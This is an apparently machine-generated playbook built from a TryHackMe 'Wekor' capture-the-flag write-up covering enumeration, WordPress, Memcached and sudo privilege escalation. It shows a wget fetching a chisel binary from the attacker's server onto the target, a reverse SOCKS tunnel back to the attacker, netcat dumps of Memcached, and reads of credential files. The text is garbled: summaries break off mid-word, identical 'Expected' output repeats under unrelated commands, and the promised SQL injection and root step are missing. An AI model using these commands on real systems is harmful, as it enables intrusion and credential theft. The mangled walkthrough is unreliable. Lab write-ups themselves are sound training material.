# Wekor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3BF3C8A03223946F`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Wekor/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Wekor/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Wekor room, you'll learn: subdomain enumeration, directory enumeration, WordPress enumeration, SQL injection, Memcached, exploiting relative path, and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Wekor room, you'll learn: subdomain enumeration, directory enumeration, WordPress enumeration, SQL injection, Memcached, exploiting relative path, and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Wekor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

nmap, gobuster, ffuf, dirb, curl, wget, netcat, socat, python, strings, file, john

## Phases

### analysis: Background

CTF challenge involving Sqli , WordPress , vhost enumeration and recognizing internal services ;) Difficulty: Medium Overall difficulty for me: Medium Initial foothold: Easy Privilege escalation: Medium

Documented artifact:
Hey Everyone! This Box is just a little CTF I've prepared recently. I hope you enjoy it as it is my first time ever creating something like this !

This CTF is focused primarily on enumeration, better understanding of services and thinking out of the box for some parts of this machine.

Feel free to ask any questions...It's okay to be confused in some parts of the box ;)

Just a quick note, Please use the domain : "wekor.thm" as it could be useful later on in the box ;)

### analysis: HTTP on Port 80

In the nmap scripting engine scanning, we can see there is a robots.txt crawler file in wekor.thm domain: We can use gobuster to bruteforce those hidden directory: Found /comingreallysoon/ directory. Another directory called /it-next? Not sure it's a rabbit hole or not. Fuzzing subdomain via ffuf: Found subdomain: site Add new subdomain to /etc/hosts: site.wekor.thm: there should be an amazing website here in about 2 weeks... Let's use gobuster to find hidden directory: Found directory /wordpres

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# curl http://wekor.thm/robots.txt
User-agent: *
Disallow: /workshop/
Disallow: /root/
Disallow: /lol/
Disallow: /agent/
Disallow: /feed
Disallow: /crawler
Disallow: /boot
Disallow: /comingreallysoon
Disallow: /interesting

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# cat  robots.txt    
heredoc> /workshop/
/root/
/lol/
/agent/
/feed
/crawler
/boot
/comingreallysoon
/interesting
heredoc> EOF
                                                                                                 
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# gobuster dir -u http://wekor.thm/ -w robots.txt -t 100              
[...]
//comingreallysoon    (Status: 301) [Size: 317] [--> http://wekor.thm/comingreallysoon/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://wekor.thm/ -H 'Host: FUZZ.wekor.thm' -t 100 -fs 23 
[...]
site                    [Status: 200, Size: 143, Words: 27, Lines: 6, Duration: 400ms]
...
{target_ip} wekor.thm site.wekor.thm
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# gobuster dir -u http://site.wekor.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 
[...]
/wordpress            (Status: 301) [Size: 320] [--> http://site.wekor.thm/wordpress/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# wpscan --url http://site.wekor.thm/wordpress/
[...]
[+] WordPress version 5.6 identified (Insecure, released on 2020-12-08).
[...

### analysis: HTTP on Port 80 (command 2)

In the nmap scripting engine scanning, we can see there is a robots.txt crawler file in wekor.thm domain: We can use gobuster to bruteforce those hidden directory: Found /comingreallysoon/ directory. Another directory called /it-next? Not sure it's a rabbit hole or not. Fuzzing subdomain via ffuf: Found subdomain: site Add new subdomain to /etc/hosts: site.wekor.thm: there should be an amazing website here in about 2 weeks... Let's use gobuster to find hidden directory: Found directory /wordpres

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# curl http://wekor.thm/comingreallysoon/
Welcome Dear Client!

We've setup our latest website on /it-next, Please go check it out!

If you have any comments or suggestions, please tweet them to @faketwitteraccount!

Thanks a lot !

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# cat  robots.txt    
heredoc> /workshop/
/root/
/lol/
/agent/
/feed
/crawler
/boot
/comingreallysoon
/interesting
heredoc> EOF
                                                                                                 
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# gobuster dir -u http://wekor.thm/ -w robots.txt -t 100              
[...]
//comingreallysoon    (Status: 301) [Size: 317] [--> http://wekor.thm/comingreallysoon/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://wekor.thm/ -H 'Host: FUZZ.wekor.thm' -t 100 -fs 23 
[...]
site                    [Status: 200, Size: 143, Words: 27, Lines: 6, Duration: 400ms]
...
{target_ip} wekor.thm site.wekor.thm
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# gobuster dir -u http://site.wekor.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 
[...]
/wordpress            (Status: 301) [Size: 320] [--> http://site.wekor.thm/wordpress/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# wpscan --url http://site.wekor.thm/wordpress/
[...]
[+] WordPress version 5.6 identified (Insecure, released on 2020-12-08).
[...

### analysis: HTTP on Port 80 (command 3)

In the nmap scripting engine scanning, we can see there is a robots.txt crawler file in wekor.thm domain: We can use gobuster to bruteforce those hidden directory: Found /comingreallysoon/ directory. Another directory called /it-next? Not sure it's a rabbit hole or not. Fuzzing subdomain via ffuf: Found subdomain: site Add new subdomain to /etc/hosts: site.wekor.thm: there should be an amazing website here in about 2 weeks... Let's use gobuster to find hidden directory: Found directory /wordpres

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# curl http://site.wekor.thm/   
Hi there!

Nothing here for now, but there should be an amazing website here in about 2 weeks, SO DON'T FORGET TO COME BACK IN 2 WEEKS!

- Jim

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# cat  robots.txt    
heredoc> /workshop/
/root/
/lol/
/agent/
/feed
/crawler
/boot
/comingreallysoon
/interesting
heredoc> EOF
                                                                                                 
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# gobuster dir -u http://wekor.thm/ -w robots.txt -t 100              
[...]
//comingreallysoon    (Status: 301) [Size: 317] [--> http://wekor.thm/comingreallysoon/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://wekor.thm/ -H 'Host: FUZZ.wekor.thm' -t 100 -fs 23 
[...]
site                    [Status: 200, Size: 143, Words: 27, Lines: 6, Duration: 400ms]
...
{target_ip} wekor.thm site.wekor.thm
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# gobuster dir -u http://site.wekor.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 
[...]
/wordpress            (Status: 301) [Size: 320] [--> http://site.wekor.thm/wordpress/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# wpscan --url http://site.wekor.thm/wordpress/
[...]
[+] WordPress version 5.6 identified (Insecure, released on 2020-12-08).
[...

### analysis: www-data to Orka

Found 1 user: Orka Found MySQL credentials in /var/www/html/site.wekor.thm/wordpress/wp-config.php: Tried password reuse for user Orka, but no dice. Internal open ports: In the above netstat command, we can see that port 11211 and 3010 is opened at localhost, which is very weird. We can use chisel to do dynamic port forwarding to determine what services are they running: Dynamic port forwarding: Using nmap to scan those ports with proxychains: Hmm... Memcached?? Memcached is a general-purpose di

Documented artifact:
┌──(root🌸siunam)-[/opt/chisel]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

www-data@osboxes:/$ wget http://{target_ip}/chiselx86 -O /tmp/chisel;chmod +x /tmp/chisel

**Expected:** www-data@osboxes:/$ cat /etc/passwd | grep /bin/bash                      
root:x:0:0:root:/root:/bin/bash
Orka:x:1001:1001::/home/Orka:/bin/bash
...
www-data@osboxes:/var/www/html/site.wekor.thm/wordpress$ cat wp-config.php
[...]
/** MySQL database username */
define( 'DB_USER', 'root' );

/** MySQL database password */
define( 'DB_PASSWORD', '{Redacted}' );
...
www-data@osboxes:/$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:11211         0.0.0.0:*               LISTEN      -               
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:3010          0.0.0.0:*               LISTEN      -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# proxychains nmap -sT -sC -sV -T4 -p3010,11211 127.0.0.1
[...]
PORT      STATE SERVICE   VERSION
3010/tcp  open  gw?
11211/tcp open  memcached Memcached 1.4.25 (uptime 2855 seconds

### analysis: www-data to Orka (command 2)

Found 1 user: Orka Found MySQL credentials in /var/www/html/site.wekor.thm/wordpress/wp-config.php: Tried password reuse for user Orka, but no dice. Internal open ports: In the above netstat command, we can see that port 11211 and 3010 is opened at localhost, which is very weird. We can use chisel to do dynamic port forwarding to determine what services are they running: Dynamic port forwarding: Using nmap to scan those ports with proxychains: Hmm... Memcached?? Memcached is a general-purpose di

Documented artifact:
┌──(root🌸siunam)-[/opt/chisel]
└─# ./chiselx64 server -p 8888 --reverse

www-data@osboxes:/$ /tmp/chisel client {target_ip}:8888 R:socks

**Expected:** www-data@osboxes:/$ cat /etc/passwd | grep /bin/bash                      
root:x:0:0:root:/root:/bin/bash
Orka:x:1001:1001::/home/Orka:/bin/bash
...
www-data@osboxes:/var/www/html/site.wekor.thm/wordpress$ cat wp-config.php
[...]
/** MySQL database username */
define( 'DB_USER', 'root' );

/** MySQL database password */
define( 'DB_PASSWORD', '{Redacted}' );
...
www-data@osboxes:/$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:11211         0.0.0.0:*               LISTEN      -               
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:3010          0.0.0.0:*               LISTEN      -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# proxychains nmap -sT -sC -sV -T4 -p3010,11211 127.0.0.1
[...]
PORT      STATE SERVICE   VERSION
3010/tcp  open  gw?
11211/tcp open  memcached Memcached 1.4.25 (uptime 2855 seconds

### analysis: www-data to Orka (command 3)

Found 1 user: Orka Found MySQL credentials in /var/www/html/site.wekor.thm/wordpress/wp-config.php: Tried password reuse for user Orka, but no dice. Internal open ports: In the above netstat command, we can see that port 11211 and 3010 is opened at localhost, which is very weird. We can use chisel to do dynamic port forwarding to determine what services are they running: Dynamic port forwarding: Using nmap to scan those ports with proxychains: Hmm... Memcached?? Memcached is a general-purpose di

```bash
echo "version" | nc -vn -w 1 127.0.0.1 11211      #Get version
echo "stats" | nc -vn -w 1 127.0.0.1 11211        #Get status
echo "stats slabs" | nc -vn -w 1 127.0.0.1 11211  #Get slabs
echo "stats items" | nc -vn -w 1 127.0.0.1 11211  #Get items of slabs with info
echo "stats cachedump  0" | nc -vn -w 1  11211  #Get key names (the 0 is for unlimited output size)
echo "get " | nc -vn -w 1 127.0.0.1 11211  #Get saved info
```

**Expected:** www-data@osboxes:/$ cat /etc/passwd | grep /bin/bash                      
root:x:0:0:root:/root:/bin/bash
Orka:x:1001:1001::/home/Orka:/bin/bash
...
www-data@osboxes:/var/www/html/site.wekor.thm/wordpress$ cat wp-config.php
[...]
/** MySQL database username */
define( 'DB_USER', 'root' );

/** MySQL database password */
define( 'DB_PASSWORD', '{Redacted}' );
...
www-data@osboxes:/$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:11211         0.0.0.0:*               LISTEN      -               
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:3010          0.0.0.0:*               LISTEN      -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Wekor]
└─# proxychains nmap -sT -sC -sV -T4 -p3010,11211 127.0.0.1
[...]
PORT      STATE SERVICE   VERSION
3010/tcp  open  gw?
11211/tcp open  memcached Memcached 1.4.25 (uptime 2855 seconds

### analysis: Orka to root

Sudo permission: User Orka is able to run /home/Orka/Desktop/bitcoin as root! transfer.py: bitcoin binary: Since it's not stripped, we can use strings to list all the strings in that binary: Found bitcoin binary password: <REDACTED_SECRET> In the strings bitcoin binary, we see that the python is NOT using an absoulte path, which could be abused to escalate to root! Exploitable: (Relative path) Not exploitable: (Absoulte path) However in the sudo permission, we see the secure_path: That means we can't exp

```py
import time
import socket
import sys
import os

result = sys.argv[1]

print "Saving " + result + " BitCoin(s) For Later Use "

test = raw_input("Do you want to make a transfer? Y/N : ")

if test == "Y":
	try:
		print "Transfering " + result + " BitCoin(s) "
		s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
		connect = s.connect(("127.0.0.1",3010))
		s.send("Transfer : " + result + "To https://transfer.bitcoins.com")
		time.sleep(2.5)
		print ("Transfer Completed Successfully...")
		time.sleep(1)
		s.close()
	except:
		print("Error!")
else:
	print("Quitting...")
	time.sleep(1)
```

**Expected:** Orka@osboxes:/$ sudo -l
[sudo] password for Orka: 
Matching Defaults entries for Orka on osboxes:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User Orka may run the following commands on osboxes:
    (root) /home/Orka/Desktop/bitcoin
...
Orka@osboxes:~/Desktop$ ls -lah
total 20K
drwxrwxr-x  2 root root 4.0K Jan 23  2021 .
drwxr-xr-- 18 Orka Orka 4.0K Jan 26  2021 ..
-rwxr-xr-x  1 root root 7.6K Jan 23  2021 bitcoin
-rwxr--r--  1 root root  588 Jan 23  2021 transfer.py
...
Orka@osboxes:~/Desktop$ strings bitcoin 
[...]
Enter the password : 
<REDACTED_SECRET>
Access Denied... 
Access Granted...
			User Manual:			
Maximum Amount Of BitCoins Possible To Transfer at a time : 9 
Amounts with more than one number will be stripped off! 
And Lastly, be careful, everything is logged :) 
Amount Of BitCoins : 
 Sorry, This is not a valid amount! 
python /home/Orka/Desktop/transfer.py %c
[...]
...
Orka@osboxes:/usr$ ls -lah
total 124K
drwxr-xr-x  11 root root 4.0K Feb 26  2019 .
drwxr-xr-x  23 root root 4.0K Jan 23  2021 ..
drwxr-x--x   2 root Orka  56K Jan 26  2021 bin
drwxr-xr-x   2 root root 4.0K Feb 26  2019 games

### analysis: Orka to root (command 2)

Sudo permission: User Orka is able to run /home/Orka/Desktop/bitcoin as root! transfer.py: bitcoin binary: Since it's not stripped, we can use strings to list all the strings in that binary: Found bitcoin binary password: <REDACTED_SECRET> In the strings bitcoin binary, we see that the python is NOT using an absoulte path, which could be abused to escalate to root! Exploitable: (Relative path) Not exploitable: (Absoulte path) However in the sudo permission, we see the secure_path: That means we can't exp

Documented artifact:
Orka@osboxes:~/Desktop$ file bitcoin 
bitcoin: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=8280915d0ebb7225ed63f226c15cee11ce960b6b, not stripped

**Expected:** Orka@osboxes:/$ sudo -l
[sudo] password for Orka: 
Matching Defaults entries for Orka on osboxes:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User Orka may run the following commands on osboxes:
    (root) /home/Orka/Desktop/bitcoin
...
Orka@osboxes:~/Desktop$ ls -lah
total 20K
drwxrwxr-x  2 root root 4.0K Jan 23  2021 .
drwxr-xr-- 18 Orka Orka 4.0K Jan 26  2021 ..
-rwxr-xr-x  1 root root 7.6K Jan 23  2021 bitcoin
-rwxr--r--  1 root root  588 Jan 23  2021 transfer.py
...
Orka@osboxes:~/Desktop$ strings bitcoin 
[...]
Enter the password : 
<REDACTED_SECRET>
Access Denied... 
Access Granted...
			User Manual:			
Maximum Amount Of BitCoins Possible To Transfer at a time : 9 
Amounts with more than one number will be stripped off! 
And Lastly, be careful, everything is logged :) 
Amount Of BitCoins : 
 Sorry, This is not a valid amount! 
python /home/Orka/Desktop/transfer.py %c
[...]
...
Orka@osboxes:/usr$ ls -lah
total 124K
drwxr-xr-x  11 root root 4.0K Feb 26  2019 .
drwxr-xr-x  23 root root 4.0K Jan 23  2021 ..
drwxr-x--x   2 root Orka  56K Jan 26  2021 bin
drwxr-xr-x   2 root root 4.0K Feb 26  2019 games

### analysis: Orka to root (command 3)

Sudo permission: User Orka is able to run /home/Orka/Desktop/bitcoin as root! transfer.py: bitcoin binary: Since it's not stripped, we can use strings to list all the strings in that binary: Found bitcoin binary password: <REDACTED_SECRET> In the strings bitcoin binary, we see that the python is NOT using an absoulte path, which could be abused to escalate to root! Exploitable: (Relative path) Not exploitable: (Absoulte path) However in the sudo permission, we see the secure_path: That means we can't exp

Documented artifact:
Orka@osboxes:~/Desktop$ ./bitcoin 
Enter the password : <REDACTED_SECRET>
Access Granted...
			User Manual:			
Maximum Amount Of BitCoins Possible To Transfer at a time : 9 
Amounts with more than one number will be stripped off! 
And Lastly, be careful, everything is logged :) 
Amount Of BitCoins : 9
Saving 9 BitCoin(s) For Later Use 
Do you want to make a transfer? Y/N : Y
Transfering 9 BitCoin(s) 
Transfer Completed Successfully...

**Expected:** Orka@osboxes:/$ sudo -l
[sudo] password for Orka: 
Matching Defaults entries for Orka on osboxes:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User Orka may run the following commands on osboxes:
    (root) /home/Orka/Desktop/bitcoin
...
Orka@osboxes:~/Desktop$ ls -lah
total 20K
drwxrwxr-x  2 root root 4.0K Jan 23  2021 .
drwxr-xr-- 18 Orka Orka 4.0K Jan 26  2021 ..
-rwxr-xr-x  1 root root 7.6K Jan 23  2021 bitcoin
-rwxr--r--  1 root root  588 Jan 23  2021 transfer.py
...
Orka@osboxes:~/Desktop$ strings bitcoin 
[...]
Enter the password : 
<REDACTED_SECRET>
Access Denied... 
Access Granted...
			User Manual:			
Maximum Amount Of BitCoins Possible To Transfer at a time : 9 
Amounts with more than one number will be stripped off! 
And Lastly, be careful, everything is logged :) 
Amount Of BitCoins : 
 Sorry, This is not a valid amount! 
python /home/Orka/Desktop/transfer.py %c
[...]
...
Orka@osboxes:/usr$ ls -lah
total 124K
drwxr-xr-x  11 root root 4.0K Feb 26  2019 .
drwxr-xr-x  23 root root 4.0K Jan 23  2021 ..
drwxr-x--x   2 root Orka  56K Jan 26  2021 bin
drwxr-xr-x   2 root root 4.0K Feb 26  2019 games

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Wekor/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Wekor/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
